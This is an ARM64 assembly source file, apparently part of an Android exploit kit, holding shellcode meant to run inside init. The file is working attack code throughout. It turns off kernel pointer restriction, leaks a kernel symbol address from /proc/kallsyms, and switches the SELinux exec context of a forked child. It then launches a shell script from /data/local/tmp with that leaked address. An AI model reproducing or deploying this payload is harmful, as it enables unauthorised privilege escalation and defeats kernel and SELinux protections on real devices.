// SPDX-License-Identifier: GPL-3.0-or-later
// Compact DirtyFrag init-domain shellcode: entry wrapper + main + jmpback slot.

.arch armv8-a
    .section .text.entry, "ax"
    .global entry
entry:
    // main must only clobber caller-saved x0-x9 and x30; x18-x29 stay untouched.
    stp x0, x30, [sp, #-16]!
    bl main
    ldp x0, x30, [sp], #16
first_inst_copy:
    .word 0xd503201f
    b jmpback_slot

.text
    .global main
    .type main, %function
main:
    // getuid() == 0 ?
    mov x8, #174
    svc #0
    cbnz x0, main_ret

    // gettid() == 1 ?
    mov x8, #178
    svc #0
    cmp x0, #1
    b.ne main_ret

    // openat(AT_FDCWD, "/dev/.dwfrag.<gen8>", O_CREAT|O_EXCL, 0); fd is closed immediately.
    // The 8-char tag is patched into the placeholder by libdirtyfrag (--lock).
    mov x3, #0
    mov x0, #-100
    adr x1, k_lock
    mov x2, #0xc0
    mov x8, #56
    svc #0
    tbnz x0, #63, main_ret
    mov x8, #57
    svc #0

    // Allocate kbuf (24) + argv (32) on stack.
    sub sp, sp, #64

    // Write "0" to /proc/sys/kernel/kptr_restrict, then close fd.
    mov x0, #-100
    adr x1, k_kptr
    mov x2, #1
    mov x8, #56
    svc #0
    tbnz x0, #63, 1f
    mov x9, x0
    adr x1, k_zero
    mov x2, #1
    mov x8, #64
    svc #0
    mov x0, x9
    mov x8, #57
    svc #0
1:
    // Read first 16 hex chars of /proc/kallsyms into [sp] (pre-zeroed), then close fd.
    stp xzr, xzr, [sp]
    mov x0, #-100
    adr x1, k_kallsyms
    mov x2, #0
    mov x8, #56
    svc #0
    tbnz x0, #63, 4f
    mov x9, x0
    mov x1, sp
    mov x2, #16
    mov x8, #63
    svc #0
    mov x0, x9
    mov x8, #57
    svc #0
4:
    strb wzr, [sp, #16]

    // fork via clone(SIGCHLD, 0, 0, 0, 0); x3 is still zero.
    mov x0, #17
    mov x1, #0
    mov x2, #0
    mov x4, #0
    mov x8, #220
    svc #0
    cbnz x0, parent_ret

    // Child: write u:r:shell:s0 to /proc/self/attr/exec, then close fd.
    mov x0, #-100
    adr x1, k_attr_exec
    mov x2, #1
    mov x8, #56
    svc #0
    tbnz x0, #63, 5f
    mov x9, x0
    adr x1, k_ctx
    mov x2, #13
    mov x8, #64
    svc #0
    mov x0, x9
    mov x8, #57
    svc #0
5:
    // argv = { "/system/bin/sh", "/data/local/tmp/rw/boot_w1.sh", kbuf, NULL }
    adr x0, k_shell
    str x0, [sp, #32]
    adr x3, k_script
    str x3, [sp, #40]
    mov x3, sp
    str x3, [sp, #48]
    str xzr, [sp, #56]
    str xzr, [sp, #24]

    add x1, sp, #32
    add x2, sp, #24
    mov x8, #221
    svc #0
    mov x0, #1
    mov x8, #93
    svc #0
6:
    b 6b

parent_ret:
    add sp, sp, #64
main_ret:
    ret
    .size main, .-main

    .balign 4
k_lock:      .asciz "/dev/.dwfrag.XXXXXXXX"
k_kptr:      .asciz "/proc/sys/kernel/kptr_restrict"
k_kallsyms:  .asciz "/proc/kallsyms"
k_zero:      .asciz "0"
k_attr_exec: .asciz "/proc/self/attr/exec"
k_ctx:       .asciz "u:r:shell:s0"
k_shell:     .asciz "/system/bin/sh"
k_script:    .asciz "/data/local/tmp/rw/boot_w1.sh"

.section .jmpback, "ax"
    .balign 4, 0
    .global jmpback_slot
jmpback_slot:
    b .
